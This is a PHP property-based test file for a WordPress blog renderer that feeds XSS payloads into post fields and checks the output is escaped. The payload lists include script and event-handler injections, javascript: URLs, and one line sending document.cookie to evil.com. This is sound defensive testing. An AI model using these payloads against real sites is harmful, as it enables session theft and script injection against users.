<?php
/**
 * Property-based test for HTML output escaping.
 *
 * **Property 7: HTML output escaping** — for post data with special HTML characters,
 * all rendered output properly escapes them in the correct context.
 *
 * **Validates: Requirements 13.1**
 *
 * Standalone test file — run with: php test-html-escaping.php
 * No framework required. Uses simple assertions and randomized inputs.
 *
 * @package OneOps_Blog
 */

// ─── Minimal WordPress Mocks ───────────────────────────────────────────────────

if ( ! defined( 'ABSPATH' ) ) {
    define( 'ABSPATH', __DIR__ . '/../' );
}

// Mock esc_html: converts special characters to HTML entities.
function esc_html( $text ) {
    return htmlspecialchars( (string) $text, ENT_QUOTES, 'UTF-8' );
}

// Mock esc_url: sanitizes URLs, blocks javascript: protocol.
function esc_url( $url ) {
    $url = trim( (string) $url );
    // Block dangerous protocols.
    if ( preg_match( '/^\s*javascript\s*:/i', $url ) ) {
        return '';
    }
    // Encode special HTML characters in URL context.
    return htmlspecialchars( $url, ENT_QUOTES, 'UTF-8' );
}

// Mock esc_attr: escapes for use in HTML attributes.
function esc_attr( $text ) {
    return htmlspecialchars( (string) $text, ENT_QUOTES, 'UTF-8' );
}

// Mock esc_html__: translatable escaped text.
function esc_html__( $text, $domain = 'default' ) {
    return esc_html( $text );
}

// Mock esc_attr__: translatable escaped attribute.
function esc_attr__( $text, $domain = 'default' ) {
    return esc_attr( $text );
}

// Mock add_shortcode: no-op.
function add_shortcode( $tag, $callback ) {}

// Mock home_url: returns a safe base URL.
function home_url( $path = '' ) {
    return 'https://example.com' . $path;
}

// Mock apply_filters: returns value unchanged.
function apply_filters( $hook, $value ) {
    return $value;
}

// Mock get_option: returns defaults.
function get_option( $option, $default = false ) {
    if ( $option === 'blogname' ) {
        return 'Test Blog';
    }
    if ( $option === 'sticky_posts' ) {
        return array();
    }
    return $default;
}

// Mock get_posts: returns empty array.
function get_posts( $args = array() ) {
    return array();
}

// Mock shortcode_atts.
function shortcode_atts( $defaults, $atts, $shortcode = '' ) {
    $atts = (array) $atts;
    $out  = array();
    foreach ( $defaults as $name => $default ) {
        if ( array_key_exists( $name, $atts ) ) {
            $out[ $name ] = $atts[ $name ];
        } else {
            $out[ $name ] = $default;
        }
    }
    return $out;
}

// ─── Load the Renderer ──────────────────────────────────────────────────────────

require_once __DIR__ . '/../includes/class-oneops-blog-renderer.php';

// ─── Test Utilities ─────────────────────────────────────────────────────────────

$test_count  = 0;
$test_passed = 0;
$test_failed = 0;
$test_errors = array();

function assert_true( $condition, $message ) {
    global $test_count, $test_passed, $test_failed, $test_errors;
    $test_count++;
    if ( $condition ) {
        $test_passed++;
    } else {
        $test_failed++;
        $test_errors[] = "FAIL: $message";
    }
}

/**
 * Generate a random XSS payload string.
 */
function random_xss_payload() {
    $payloads = array(
        '<script>alert("xss")</script>',
        '<img onerror=alert(1) src=x>',
        '<svg onload=alert(1)>',
        '"><script>document.cookie</script>',
        "' onmouseover='alert(1)'",
        '<iframe src="javascript:alert(1)">',
        '<body onload=alert(1)>',
        '<input onfocus=alert(1) autofocus>',
        '<marquee onstart=alert(1)>',
        '<div style="background:url(javascript:alert(1))">',
        '&lt;already-encoded&gt;',
        '<a href="javascript:void(0)">click</a>',
        '<script>fetch("https://evil.com?c="+document.cookie)</script>',
        '{{constructor.constructor("alert(1)")()}}',
        '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">',
    );
    return $payloads[ rand( 0, count( $payloads ) - 1 ) ];
}

/**
 * Generate a random malicious URL.
 */
function random_malicious_url() {
    $urls = array(
        'javascript:alert(1)',
        'javascript:alert(document.cookie)',
        'data:text/html,<script>alert(1)</script>',
        'https://example.com/path?q=<script>alert(1)</script>',
        'https://example.com/"onmouseover="alert(1)',
        "https://example.com/path?a=1&b=2&c='test'",
        'https://example.com/<img src=x>',
        'vbscript:alert(1)',
    );
    return $urls[ rand( 0, count( $urls ) - 1 ) ];
}

/**
 * Create a post data array with XSS payloads in various fields.
 */
function create_malicious_post( $title = null, $excerpt = null, $author_name = null, $link = null, $date = null ) {
    return array(
        'id'           => 1,
        'slug'         => 'test-post',
        'title'        => $title ?? random_xss_payload(),
        'excerpt'      => $excerpt ?? random_xss_payload(),
        'date'         => '2025-01-15T10:00:00+00:00',
        'date_human'   => $date ?? random_xss_payload(),
        'reading_time' => 5,
        'author'       => array(
            'id'       => 1,
            'name'     => $author_name ?? random_xss_payload(),
            'avatar'   => 'https://example.com/avatar.jpg',
            'initials' => 'TE',
        ),
        'image'        => null,
        'categories'   => array(),
        'link'         => $link ?? 'https://example.com/test-post',
    );
}

// ─── Property 7: HTML output escaping ───────────────────────────────────────────
// **Validates: Requirements 13.1**
// For post data with special HTML characters, all rendered output properly escapes
// them in the correct context.

echo "=== Property 7: HTML output escaping ===\n";
echo "    Validates: Requirements 13.1\n\n";

// ─── Test 1: Script tags in title are escaped in render_card ────────────────────

echo "  [1] Script tags in title are escaped...\n";

$post = create_malicious_post( '<script>alert("xss")</script>' );
$html = Oneops_Blog_Renderer::render_card( $post );

assert_true(
    strpos( $html, '<script>' ) === false,
    'render_card: output should not contain raw <script> tag'
);
assert_true(
    strpos( $html, '</script>' ) === false,
    'render_card: output should not contain raw </script> tag'
);
assert_true(
    strpos( $html, '&lt;script&gt;' ) !== false,
    'render_card: script tag should be HTML-encoded as &lt;script&gt;'
);

// ─── Test 2: Event handler attributes in excerpt are escaped ────────────────────

echo "  [2] Event handlers in excerpt are escaped...\n";

$post = create_malicious_post( 'Safe Title', '<img onerror=alert(1)>' );
$html = Oneops_Blog_Renderer::render_card( $post );

// The raw <img tag should not appear — it should be entity-encoded.
assert_true(
    strpos( $html, '<img onerror' ) === false,
    'render_card: output should not contain raw <img onerror tag'
);
assert_true(
    strpos( $html, '&lt;img onerror' ) !== false,
    'render_card: img tag with onerror should be HTML-encoded'
);

// ─── Test 3: Special chars in author name are escaped ───────────────────────────

echo "  [3] Special chars in author name are escaped...\n";

$post = create_malicious_post( 'Safe Title', 'Safe excerpt', 'John "Doe" <evil>' );
$html = Oneops_Blog_Renderer::render_card( $post );

assert_true(
    strpos( $html, '"Doe"' ) === false,
    'render_card: unescaped double quotes should not appear in author name context'
);
assert_true(
    strpos( $html, '<evil>' ) === false,
    'render_card: raw <evil> should not appear in output'
);
assert_true(
    strpos( $html, '&lt;evil&gt;' ) !== false,
    'render_card: <evil> should be encoded as &lt;evil&gt;'
);
assert_true(
    strpos( $html, '&quot;Doe&quot;' ) !== false,
    'render_card: quotes in author name should be encoded as &quot;'
);

// ─── Test 4: javascript: URLs are blocked or sanitized in link ──────────────────

echo "  [4] Malicious URLs are sanitized...\n";

$post = create_malicious_post( 'Safe Title', 'Safe excerpt', 'Author', 'javascript:alert(1)' );
$html = Oneops_Blog_Renderer::render_card( $post );

assert_true(
    strpos( $html, 'javascript:' ) === false,
    'render_card: javascript: protocol should not appear in rendered link'
);

// ─── Test 5: HTML in date field is escaped ──────────────────────────────────────

echo "  [5] HTML in date field is escaped...\n";

$post = create_malicious_post( 'Safe Title', 'Safe excerpt', 'Author', 'https://example.com/post', '<b>Jan</b> 15' );
$html = Oneops_Blog_Renderer::render_card( $post );

assert_true(
    strpos( $html, '<b>Jan</b>' ) === false,
    'render_card: raw <b> tag should not appear in date context'
);
assert_true(
    strpos( $html, '&lt;b&gt;Jan&lt;/b&gt;' ) !== false,
    'render_card: <b> in date should be HTML-encoded'
);

// ─── Test 6: render_section_divider escapes label ───────────────────────────────

echo "  [6] Section divider label is escaped...\n";

$label = '<script>alert("xss")</script>';
$html  = Oneops_Blog_Renderer::render_section_divider( $label );

assert_true(
    strpos( $html, '<script>' ) === false,
    'render_section_divider: should not contain raw <script> tag'
);
assert_true(
    strpos( $html, '&lt;script&gt;' ) !== false,
    'render_section_divider: script tag should be HTML-encoded'
);

$label2 = 'Latest "posts" & <more>';
$html2  = Oneops_Blog_Renderer::render_section_divider( $label2 );

assert_true(
    strpos( $html2, '&amp;' ) !== false,
    'render_section_divider: ampersand should be encoded as &amp;'
);
assert_true(
    strpos( $html2, '&lt;more&gt;' ) !== false,
    'render_section_divider: angle brackets should be encoded'
);
assert_true(
    strpos( $html2, '&quot;posts&quot;' ) !== false,
    'render_section_divider: quotes should be encoded as &quot;'
);

// ─── Test 7: Property-based — randomized XSS payloads in all fields ─────────────

echo "  [7] Property-based: randomized XSS payloads (100 iterations)...\n";

for ( $i = 0; $i < 100; $i++ ) {
    $post = create_malicious_post();
    $html = Oneops_Blog_Renderer::render_card( $post );

    // The output should never contain unescaped script tags.
    assert_true(
        preg_match( '/<script\b/i', $html ) === 0,
        "Random #$i render_card: should not contain unescaped <script"
    );

    // The output should never contain raw event handlers inside HTML tags.
    // We look for patterns like <tag ... onXXX=... > which indicate unescaped user input
    // that has made it into an actual HTML tag attribute position.
    // Note: escaped text like &lt;svg onload=alert(1)&gt; is SAFE because it renders as text.
    assert_true(
        preg_match( '/<[a-z][^>]*\s+on\w+\s*=/i', $html ) === 0,
        "Random #$i render_card: should not contain event handlers inside HTML tags"
    );

    // The output should not contain dangerous HTML elements from user input.
    // The card legitimately contains <svg class="oob-card__hexagon"...> for decoration,
    // so we exclude that known safe SVG. Any other <svg, <img, <iframe etc. would indicate
    // unescaped user data.
    $dangerous_patterns = array( '<img ', '<iframe ', '<body ', '<input ', '<marquee ', '<math ' );
    foreach ( $dangerous_patterns as $pattern ) {
        assert_true(
            stripos( $html, $pattern ) === false,
            "Random #$i render_card: should not contain unescaped '$pattern'"
        );
    }

    // For SVG specifically, only the decorative hexagon should exist.
    // Count SVG occurrences — there should be exactly 1 (the hexagon).
    $svg_count = substr_count( strtolower( $html ), '<svg ' );
    assert_true(
        $svg_count === 1,
        "Random #$i render_card: should have exactly 1 SVG (hexagon), found $svg_count"
    );
}

// ─── Test 8: Property-based — render_section_divider with random payloads ───────

echo "  [8] Property-based: section divider with random payloads (50 iterations)...\n";

for ( $i = 0; $i < 50; $i++ ) {
    $label = random_xss_payload();
    $html  = Oneops_Blog_Renderer::render_section_divider( $label );

    assert_true(
        preg_match( '/<script\b/i', $html ) === 0,
        "Random divider #$i: should not contain unescaped <script"
    );

    // Check that no event handlers appear inside actual HTML tags.
    // Escaped text like &lt;svg onload=... is safe (renders as visible text, not executable).
    assert_true(
        preg_match( '/<[a-z][^>]*\s+on\w+\s*=/i', $html ) === 0,
        "Random divider #$i: should not contain event handlers inside HTML tags"
    );

    // The divider structure should remain intact
    assert_true(
        strpos( $html, 'oob-divider' ) !== false,
        "Random divider #$i: should still have the oob-divider class"
    );
}

// ─── Test 9: Verify proper encoding of all HTML special characters ──────────────

echo "  [9] Verify all HTML special characters are properly encoded...\n";

$special_chars_post = create_malicious_post(
    'Test & "title" <with> \'special\' chars',
    'Excerpt & "content" <with> \'special\' chars',
    'Author & "name" <with> \'quotes\'',
    'https://example.com/path?a=1&b=2',
    'Jan <1> & "2025"'
);

$html = Oneops_Blog_Renderer::render_card( $special_chars_post );

// In text context, & should be &amp;
assert_true(
    strpos( $html, '&amp;' ) !== false,
    'Special chars: ampersand should be encoded as &amp; in output'
);

// In text context, < should be &lt;
assert_true(
    strpos( $html, '&lt;with&gt;' ) !== false || strpos( $html, '&lt;1&gt;' ) !== false,
    'Special chars: angle brackets should be encoded as &lt; and &gt;'
);

// In text context, " should be &quot;
assert_true(
    strpos( $html, '&quot;' ) !== false,
    'Special chars: double quotes should be encoded as &quot;'
);

// ─── Test 10: URLs with special characters are properly escaped ─────────────────

echo "  [10] URLs with special characters are properly escaped...\n";

$url_test_post = create_malicious_post(
    'Title',
    'Excerpt',
    'Author',
    'https://example.com/path?q=<script>&x="test"'
);

$html = Oneops_Blog_Renderer::render_card( $url_test_post );

// The URL in href should have special chars escaped
assert_true(
    strpos( $html, 'href="https://example.com/path' ) !== false,
    'URL: should preserve valid URL base in href attribute'
);
assert_true(
    strpos( $html, '<script>' ) === false,
    'URL: should not contain raw <script> in href context'
);

// ─── Results ────────────────────────────────────────────────────────────────────

echo "\n═══════════════════════════════════════════\n";
echo "  RESULTS: $test_passed passed, $test_failed failed (total: $test_count)\n";
echo "═══════════════════════════════════════════\n";

if ( $test_failed > 0 ) {
    echo "\nFailures:\n";
    foreach ( $test_errors as $error ) {
        echo "  • $error\n";
    }
    exit( 1 );
}

echo "\n✓ All property tests passed!\n";
exit( 0 );
